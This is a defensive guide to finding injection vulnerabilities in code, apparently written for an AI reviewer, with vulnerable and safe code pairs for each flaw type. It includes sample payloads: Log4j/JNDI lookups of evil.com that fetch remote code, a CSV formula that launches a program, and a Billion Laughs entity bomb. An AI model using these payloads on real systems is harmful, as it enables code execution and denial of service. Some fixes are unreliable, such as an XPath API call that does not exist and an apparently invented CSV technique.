## Capability Objective

Based on data flow and context analysis, determine real injection risks, identify reachable injection points, and distinguish legitimate associations from malicious injection.

---

## Pre-assessment

Obtain:
- Input sources: user input/network data/file content/environment variables/database
- Input types: string/JSON/XML/command/URL path
- Data flow paths: the complete delivery chain from input to execution point
- Encoding and escaping mechanisms: whether input validation, filtering, escaping, encoding exist
- Execution context: the execution environment where the injection point resides (command line/database/XML/HTML/logs)
- Languages and frameworks: the security APIs and protection mechanisms used
- Whether secure abstraction layers such as ORMs and template engines are used

---

## Analysis Process

### Step 1 — Identify suspected injection points
Locate possible injection execution points:
- Command execution: `exec`, `system`, `eval`, `Runtime.exec`, `subprocess`
- SQL queries: native SQL concatenation, dynamic query construction
- XML processing: XML parsers, XPath/XQuery evaluation
- HTML output: template engines, innerHTML, document.write
- Log output: logging functions, exception messages
- File operations: CSV export, file path concatenation

### Step 2 — Trace tainted data flows
- Breadth-first tracing: from user input to all possible impact points
- Backward tracing: from injection points back to data sources
- Data transformation chain: identify transformation operations during data passing
- Taint dissipation points: sanitization functions, encoding, type conversion

### Step 3 — Verify protection mechanisms
- Input validation: whitelist/blacklist, length limits, format validation
- Output encoding: HTML encoding, XML encoding, URL encoding, shell escaping
- Parameterized queries: prepared statements, bound parameters
- Permission control: execution permissions, file access restrictions
- Framework protection: ORMs, automatic escaping in template engines, CSRF protection

### Step 4 — Determine real risk
- Reachability: whether the injection point can be triggered externally
- Controllability: whether an attacker can control the injected payload
- Context: the syntactic validity of the injected content in the target context
- Impact scope: potential harm after successful injection

---

## Risk Pattern Classification

### CAT-0020 Command injection
The application passes untrusted data as a command or part of a command to the operating system executor.

**Trigger conditions**:
- Directly concatenating user input into command strings: `system("ls " + user_input)`
- Using functions such as `exec`, `Runtime.exec`, `subprocess`, `os.system`
- Not properly escaping or validating input
- Passing user input to commands through environment variables

**Analysis methods**:
1. Identify all function calls at command execution points
2. Trace the construction process of command strings and look for user input participation points
3. Check whether parameterized command execution methods (such as array arguments) are used
4. Verify whether input has whitelist validation or syntax filtering

**Typical vulnerability patterns**:
```c
// Dangerous: directly concatenating input
system("cat " + filename);

// Safe: use parameterized or whitelist validation
if (isValidFilename(filename)) {
    execlp("cat", "cat", filename, NULL);
}
```

**Protective measures**:
- Use parameterized APIs instead of string concatenation
- Input whitelist validation (file names, command options)
- Shell metacharacter escaping or removal: `| & ; $ ( ) < > \t \n`
- Downgrade privileges and use the principle of least privilege

---

### CWD-1073 XSS injection (cross-site scripting)
The application allows untrusted data to be displayed in generated web pages without proper escaping or validation.

**Trigger conditions**:
- User input inserted directly into HTML documents: `<div>${user_input}</div>`
- Using dangerous APIs such as `innerHTML`, `document.write`, `eval`
- Using JavaScript template strings to concatenate unescaped content
- Not properly encoding the output context (HTML attributes, JavaScript, CSS, URL)

**Analysis methods**:
1. Trace the complete path from user input to page output
2. Identify the output context (HTML content, attributes, JavaScript, CSS, URL)
3. Check whether automatic escaping of the template engine is used
4. Verify whether context-aware encoding functions are used correctly

**Typical vulnerability patterns**:
```javascript
// Dangerous: unescaped output
element.innerHTML = user_input;

// Safe: use textContent or appropriate encoding
element.textContent = user_input;
// Or
element.innerHTML = escapeHtml(user_input);
```

**Protective measures**:
- Use template engines with automatic escaping enabled
- Use appropriate encoding based on output context: HTML entity encoding, JavaScript encoding, URL encoding
- Implement Content Security Policy (CSP)
- Use whitelist filtering (such as DOMPurify) for rich text content

---

### CWD-1081 XML injection
The application inserts untrusted data as XML content without proper validation or encoding.

**Trigger conditions**:
- User input concatenated directly as XML content: `"<user>" + input + "</user>"`
- Concatenating user data when constructing XML SOAP requests
- Not validating special XML characters: `<` `>` `&` `'` `"`
- Insecure XML parser configuration

**Analysis methods**:
1. Locate code locations where XML documents are constructed and output
2. Check how XML content is concatenated
3. Verify whether special XML characters are escaped
4. Check whether the XML parser disables external entities (to prevent XXE)

**Typical vulnerability patterns**:
```python
# Dangerous: direct concatenation
xml = "<user>" + username + "</user>"

# Safe: use an XML builder
user_elem = ET.SubElement(root, "user")
user_elem.text = username
```

**Protective measures**:
- Use APIs provided by XML libraries to build XML instead of string concatenation
- XML-encode inserted content
- Disable external entity processing in the XML parser (to prevent XXE)
- Validate the format and length of user input

---

### CWD-1082 XPath injection
The application includes untrusted data as part of an XPath query, potentially leading to unauthorized data access.

**Trigger conditions**:
- User input concatenated directly into XPath expressions: `"//user[name='" + user_input + "']"`
- Dynamically constructing XPath query statements
- Not escaping XPath metacharacters in input

**Analysis methods**:
1. Identify all XPath query construction points
2. Check how user input participates in query construction
3. Verify whether parameterized XPath or whitelist validation exists
4. Trace how query results are used

**Typical vulnerability patterns**:
```java
// Dangerous: string concatenation
XPathExpression expr = xpath.compile("//user[name='" + username + "']");

// Safe: use parameterized XPath or precompiled tests
if (username.matches("[a-zA-Z0-9]+")) {
    XPathExpression expr = xpath.compile("//user[name=?]");
    expr.setVariable("username", username);
}
```

**Protective measures**:
- Use parameterized XPath queries (such as XQuery 3.0)
- Input whitelist validation, limited to valid node names or attribute values
- Escape XPath metacharacters in input: `' " `= < > ( ) / @ * [ ], etc.
- Use least-privilege XPath expressions and avoid overly broad axes (such as `//`)

---

### CWD-1083 XQuery injection
The application includes untrusted data as part of an XQuery query, potentially leading to data disclosure or tampering.

**Trigger conditions**:
- User input concatenated directly into XQuery expressions
- Dynamically constructing XQuery query statements
- Not properly escaping or validating input

**Analysis methods**:
1. Identify locations where XQuery queries are dynamically constructed
2. Check the role of user input in the query
3. Verify whether parameter binding is used instead of concatenation
4. Evaluate the query's impact scope on data

**Typical vulnerability patterns**:
```xquery
(: Dangerous: string concatenation :)
let $query := concat("for $user in //user[name='", $input, "'] return $user")

(: Safe: use parameterization or precompilation :)
declare variable $username as xs:string external;
for $user in //user[name=$username] return $user
```

**Protective measures**:
- Use external variables to parameterize XQuery queries
- Input whitelist validation
- Restrict query permissions and result set size
- Review queries and avoid dangerous XQuery features (such as file: functions)

---

### CWD-1084 XSLT injection
The application includes untrusted data as part of an XSLT transformation, potentially leading to code execution.

**Trigger conditions**:
- User input participates in the construction of XSLT stylesheets
- Using untrusted XSLT for XML transformation
- Allowing XSLT extension functions (such as `document()`, `xsl:script`)
- Not restricting the security settings of the XSLT processor

**Analysis methods**:
1. Check how the XSLT stylesheet is generated
2. Verify whether users are allowed to upload or provide XSLT
3. Check the security configuration of the XSLT processor
4. Identify whether dangerous extension features are enabled

**Typical vulnerability patterns**:
```java
// Dangerous: using dynamic XSLT
TransformerFactory factory = TransformerFactory.newInstance();
Transformer transformer = factory.newTransformer(new StreamSource(userProvidedXSLT));

// Safe: use predefined, trusted XSLT
Transformer transformer = factory.newTransformer(new StreamSource("/secure/transform.xsl"));
factory.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true);
```

**Protective measures**:
- Disable dynamic XSLT loading; use only predefined, trusted stylesheets
- Enable the secure processing feature for XML: `FEATURE_SECURE_PROCESSING`
- Disable XSLT extension functions and external entities
- Properly escape and validate output

---

### CWD-1085 JSON injection
The application inserts untrusted data as JSON content, potentially leading to JSON structure tampering or injection.

**Trigger conditions**:
- User input concatenated directly into JSON strings: `'{"name":"' + input + '"}'`
- Insecure JSON parser configuration
- JSON hijacking attacks (JSONP abuse)
- Exploiting JSON parser features for injection

**Analysis methods**:
1. Identify how JSON data is constructed
2. Check whether string concatenation is used instead of JSON libraries
3. Verify the security settings of the JSON parser
4. Check how JSONP is used

**Typical vulnerability patterns**:
```javascript
// Dangerous: string concatenation
const json = '{"user":"' + userInput + '"}';

// Safe: use JSON.stringify or library functions
const json = JSON.stringify({user: userInput});
```

**Protective measures**:
- Use standard JSON libraries to build and parse JSON
- Properly encode output (such as XSS-preventing context encoding)
- Avoid insecure JSONP and use CORS instead
- Verify the integrity of JSON

---

### CWD-1086 CRLF injection
The application inserts untrusted data into HTTP response headers or other line-separated locations, potentially leading to header injection or request smuggling.

**Trigger conditions**:
- User input setting HTTP response headers directly: `Set-Cookie: user=` + user_input
- Newline characters in redirect URLs not filtered
- Log files using user input without escaping newline characters
- Unfiltered input used in email message bodies

**Analysis methods**:
1. Check all locations where HTTP response headers are set
2. Trace the construction process of redirect URLs
3. Check how user input is handled in log output
4. Verify whether CRLF characters are filtered or escaped

**Typical vulnerability patterns**:
```http
// Dangerous: setting response headers directly
Set-Cookie: user=<CR><LF>X-Hacked-Header: value

// Safe: validate input or remove dangerous characters
response.setHeader("Set-Cookie", validateHeaderValue(userInput));
```

**Protective measures**:
- Filter CR (\r, 0x0d) and LF (\n, 0x0a) characters from all user input
- Strictly validate response header values
- Use safe HTTP library functions to set response headers
- Avoid logging unescaped user input

---

### CWD-1089 Log injection (improper handling in logs)
The application records untrusted data directly into log files without escaping or handling special characters.

**Trigger conditions**:
- User input logged directly in logs without escaping
- Log parsers deceived by injected newline or control characters
- Log forgery attacks carried out through log injection
- Using log files as a vector for injecting into other systems

**Analysis methods**:
1. Identify all log recording calls
2. Check whether user input is written directly to logs
3. Verify whether special characters (CRLF, control characters) are escaped
4. Consider how logs are subsequently used and parsed

**Typical vulnerability patterns**:
```java
// Dangerous: logging directly
logger.info("User login: " + username);

// Safe: escape or normalize
logger.info("User login: " + sanitizeForLog(username));
```

**Protective measures**:
- Normalize user input, removing or escaping control characters
- Use structured log formats (JSON) to encode data
- Mask sensitive information
- Restrict access permissions for logs

---

### CAT-0022 Code injection
The application allows untrusted code or expressions to execute, potentially leading to arbitrary code execution.

**Trigger conditions**:
- Using `eval()` or similar dynamic code execution functions
- Deserializing untrusted objects
- Template engines that allow arbitrary code execution
- Dynamically loading external code or plugins

**Analysis methods**:
1. Identify all dynamic code execution points: `eval`, `exec`, `Function` constructor
2. Check whether deserialization operations validate the data source
3. Verify the security configuration of the template engine
4. Check the mechanism for dynamically loading code

**Typical vulnerability patterns**:
```javascript
// Dangerous: eval execution
eval("someFunction('" + userInput + "')");

// Dangerous: deserialization
Object obj = ois.readObject(); // Unfiltered input

// Safe: use a secure template engine to avoid code execution
const template = Mustache.compile(userTemplate); // Mustache prohibits code execution by default
```

**Protective measures**:
- Avoid dynamic code execution such as `eval()` and `exec()`
- Use secure template engines (limited to data binding)
- Validate the data source and integrity before deserialization
- Implement strict input validation and whitelisting
- Use sandbox environments to isolate code execution

---

### CAT-0023 Resource injection
The application allows untrusted data to specify system resources (files, URLs, ports), potentially leading to path traversal or SSRF.

**Trigger conditions**:
- User input used directly as file paths: `fopen(user_input)`
- User input specifying URLs to request: `fetch(user_input)`
- User input specifying port numbers or network addresses
- Resource paths not validated or normalized

**Analysis methods**:
1. Identify all resource open or request operations
2. Check how user input affects resource paths
3. Verify path normalization logic (handling `../`, etc.)
4. Check whether the resource access scope is restricted

**Typical vulnerability patterns**:
```python
# Dangerous: path traversal
file_path = os.path.join(base_dir, filename)  # filename may contain ../

with open(file_path) as f:
    content = f.read()

# Dangerous: SSRF
response = requests.get(user_url)

# Safe: path validation and restriction
safe_path = os.path.normpath(os.path.join(base_dir, filename))
if not safe_path.startswith(base_dir):
    raise ValueError("Invalid path")
```

**Protective measures**:
- Normalize paths and verify they are within the allowed scope
- Use whitelists to restrict accessible resources
- Apply domain restrictions and internal IP checks to URLs (to prevent SSRF)
- Access resources following the principle of least privilege

---

### CWD-1845 JNDI injection
The application uses untrusted data for JNDI lookups, potentially leading to remote code execution.

**Trigger conditions**:
- User input passed as a JNDI name: `ctx.lookup(user_input)`
- Using JNDI strings in logging frameworks such as Log4j
- Not disabling dangerous JNDI protocols (rmi, ldap, iiop)
- Using vulnerable Java or framework versions

**Analysis methods**:
1. Identify all JNDI lookup calls
2. Trace the data flow passed to `lookup()`
3. Check whether vulnerable frameworks such as Log4j are used
4. Verify whether JNDI protocols are restricted

**Typical vulnerability patterns**:
```java
// Dangerous: JNDI injection
Context ctx = new InitialContext();
Object obj = ctx.lookup(user_input); // user_input may be ldap://evil.com/exploit

// Dangerous: Log4j vulnerability
logger.error("User: ${jndi:rmi://evil.com/exploit}");

// Safe: validate input or disable dangerous protocols
if (isValidJndiName(jndiName)) {
    ctx.lookup(jndiName);
}
```

**Protective measures**:
- Disable dangerous JNDI protocols: `com.sun.jndi.rmi.object.trustURLCodebase=false`
- Perform whitelist validation on JNDI names
- Upgrade to fixed versions (Log4j 2.15+, JDK 6u211+, 7u201+)
- Remove JNDI support from the message lookup plugin (Action=omitMessage)

---

### CAT-0024 Improper handling of special elements in data query logic (such as SQL injection)
The application includes untrusted data as part of a database query, potentially leading to SQL injection.

**Trigger conditions**:
- User input concatenated directly into SQL statements: `"SELECT * FROM users WHERE name='" + input + "'"`
- Dynamically constructing SQL queries
- Not using parameterized queries
- Not escaping or filtering special SQL characters

**Analysis methods**:
1. Identify all locations where SQL queries are constructed
2. Check whether parameterized queries (PreparedStatement) are used
3. Verify whether user input participates in SQL concatenation
4. Trace input validation and filtering mechanisms

**Typical vulnerability patterns**:
```java
// Dangerous: SQL concatenation
String query = "SELECT * FROM users WHERE name='" + username + "'";

// Safe: parameterized query
PreparedStatement stmt = conn.prepareStatement(
    "SELECT * FROM users WHERE name = ?");
stmt.setString(1, username);
```

**Protective measures**:
- Always use parameterized queries (PreparedStatement)
- Input validation and type checking
- Least-privilege database accounts
- Parameterized queries with ORM frameworks (such as Hibernate, MyBatis)
- Avoid concatenating dynamic SQL in stored procedures

---

### CWD-1113 CSV injection
The application exports user-provided data in CSV format, potentially leading to formula injection attacks.

**Trigger conditions**:
- User input written directly into CSV cells without escaping
- Exported CSVs opened in applications such as Excel
- Input starting with formula characters: `=`, `-`, `+`, `@`
- Dangerous function calls not sanitized: `HYPERLINK()`, `CMD()`, `POWER()`

**Analysis methods**:
1. Identify all CSV export operations
2. Check whether user input is written directly to CSV
3. Verify whether dangerous characters are escaped or removed
4. Consider the subsequent usage environment of the exported data

**Typical vulnerability patterns**:
```python
# Dangerous: direct export
csv_writer.writerow([user_input, email, phone])
# If user_input is =cmd|' /C calc'!A0, calc will be executed in Excel

# Safe: escape dangerous characters
safe_input = user_input
if safe_input.startswith(('=', '-', '+', '@')):
    safe_input = "'" + safe_input
csv_writer.writerow([safe_input, email, phone])
```

**Protective measures**:
- Add a single-quote prefix to cells starting with `=`, `-`, `+`, `@`
- Use safe CSV libraries that handle escaping automatically
- Filter or replace dangerous function names
- Provide a safe CSV export format (such as using the TextBoxValueSl technique)

---

### CWD-1114 XML external entity attack (XXE)
The application enables external entity resolution when parsing XML, potentially leading to sensitive data disclosure or SSRF.

**Trigger conditions**:
- XML parser has external entity processing enabled
- Parsing untrusted XML input
- Not disabling DTD or external entity resolution
- Using vulnerable XML configurations

**Analysis methods**:
1. Identify all XML parsing operations
2. Check the XML parser configuration
3. Verify whether external entity resolution is disabled
4. Trace the data sources of XML input

**Typical vulnerability patterns**:
```java
// Dangerous: default configuration allows external entities
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
Document doc = db.parse(userXml); // May trigger an XXE attack

// Safe: disable external entities
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
DocumentBuilder db = dbf.newDocumentBuilder();
Document doc = db.parse(userXml);
```

**Protective measures**:
- Disable DTD processing: `disallow-doctype-decl=true`
- Disable external entities: `external-general-entities=false`, `external-parameter-entities=false`
- Use secure XML parser configuration (`FEATURE_SECURE_PROCESSING`)
- Use safer formats such as JSON instead of XML
- Upgrade to XML library versions that fix the vulnerability

---

### CWD-1115 XML internal entity expansion (XEE)
The application does not limit internal entity expansion when parsing XML, potentially leading to denial-of-service attacks.

**Trigger conditions**:
- XML parser does not limit entity expansion
- Recursive entity definitions allowed
- Parsing untrusted XML input
- Large numbers of nested entities causing resource exhaustion

**Analysis methods**:
1. Identify XML parsing operations
2. Check the parser's limits on entity expansion
3. Verify the size and complexity of input XML
4. Consider the Billion Laughs attack vector

**Typical vulnerability patterns**:
```xml
<!-- Billion Laughs attack example -->
<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<lolz>&lol3;</lolz>
```

**Protective measures**:
- Limit the depth and size of entity expansion
- Disable DTD processing or at least restrict internal entities
- Use XML parsers with secure configuration
- Limit the size and complexity of input XML
- Upgrade vulnerable XML library versions

---

## Code Analysis Perspectives

### Taint analysis
- **Taint marking**: Mark user input as tainted
- **Taint propagation**: Trace the propagation chain of tainted data in the code
- **Taint sink**: Identify injection points (dangerous use locations of tainted data)
- **Taint sanitization**: Identify operations such as input validation, encoding, and escaping

### Context analysis
- **Output context**: Differentiate contexts such as HTML content, attributes, JavaScript, CSS, and URL
- **Encoding requirements**: Determine the appropriate encoding method based on the context
- **Syntax analysis**: Verify the validity of injected content in the target context

### Data flow analysis
- **Forward tracing**: The complete path from input to output
- **Backward tracing**: From injection points back to data sources
- **Cross-function/module tracing**: Identify data passing across boundaries

### Validation mechanism analysis
- **Input validation**: Whitelist/blacklist, length, format validation
- **Output encoding**: Correct use of encoding functions
- **Type safety**: The role of strong type constraints in preventing injection
- **Framework protection**: The security of abstraction layers such as ORMs and template engines

---

## Typical Trigger Conditions

| Injection Type | High-frequency Trigger Conditions |
|---------|-------------|
| Command injection | `system()` concatenating input, shell characters not filtered |
| XSS injection | `innerHTML`, unescaped template rendering |
| XML injection | Building XML by string concatenation |
| SQL injection | SQL statements built by string concatenation, parameterized queries not used |
| Log injection | Direct logging of user input, newline characters not escaped |
| CRLF injection | User input in response headers with CR/LF not filtered |
| Resource injection | File path concatenation, SSRF |
| JNDI injection | `ctx.lookup(user_input)`, Log4j vulnerability |
| XXE attack | XML parser enables external entities by default |
| XEE attack | XML internal entity expansion not limited |
| CSV injection | Formula characters exported to CSV without escaping |
| Code injection | `eval()`, insecure deserialization |

---

## Conclusion Template

```
## Conclusion
[Issue exists + severity: High/Medium/Low + injection type]

## Injection Points and Data Flow
- Injection type: [command injection/XSS/SQL injection, etc.]
- Injection location: [file:line number] [function name]
- Input source: [user input/environment variables/network data, etc.]
- Taint propagation path: [detailed data flow tracing]

## Evidence Chain and Logical Reasoning
1. Code evidence: specific code lines and data flows
2. Taint tracking: how input is passed to the injection point
3. Vulnerability description: the specific injection vulnerability
4. Reasoning: why it leads to injection attacks

## Real Trigger Conditions
Input conditions, data flow paths, exploitability assessment

## Impact Assessment
| Dimension | Assessment | Description |
|------|------|------|
| Exploitability | High/Medium/Low | Difficulty of attacker control |
| Impact scope | High/Medium/Low | Data disclosure/code execution/file system access/DoS |
| Business impact | High/Medium/Low | |

## Recommended Changes
Solution 1 + code example + pros and cons
Recommended: XXX

## Boundaries and Uncertainties
Confirmed facts, uncertain assumptions, recommended investigation points
```

---

## Not "Execution Logic"

This document serves only as a knowledge reference and structured guide; it does not execute code, perform automatic scanning, generate fix scripts, or make final judgments. The model should reason in combination with specific business scenarios rather than perform mechanical matching.

---

## Typical False-Positive Scenarios

Should not report:
- Correct use of parameterized queries or prepared statements
- Input strictly validated through a whitelist
- Automatic escaping mechanisms provided by frameworks (such as Vue's v-text)
- Correct output after secure encoding
- Internal data flows that cannot be triggered externally
- Content already filtered by security libraries (such as DOMPurify)
- Fixed templates in format strings
- Output that has gone through context-aware encoding

---

**Document Version**: v1.0 | **Applicable Languages**: Multi-language general-purpose
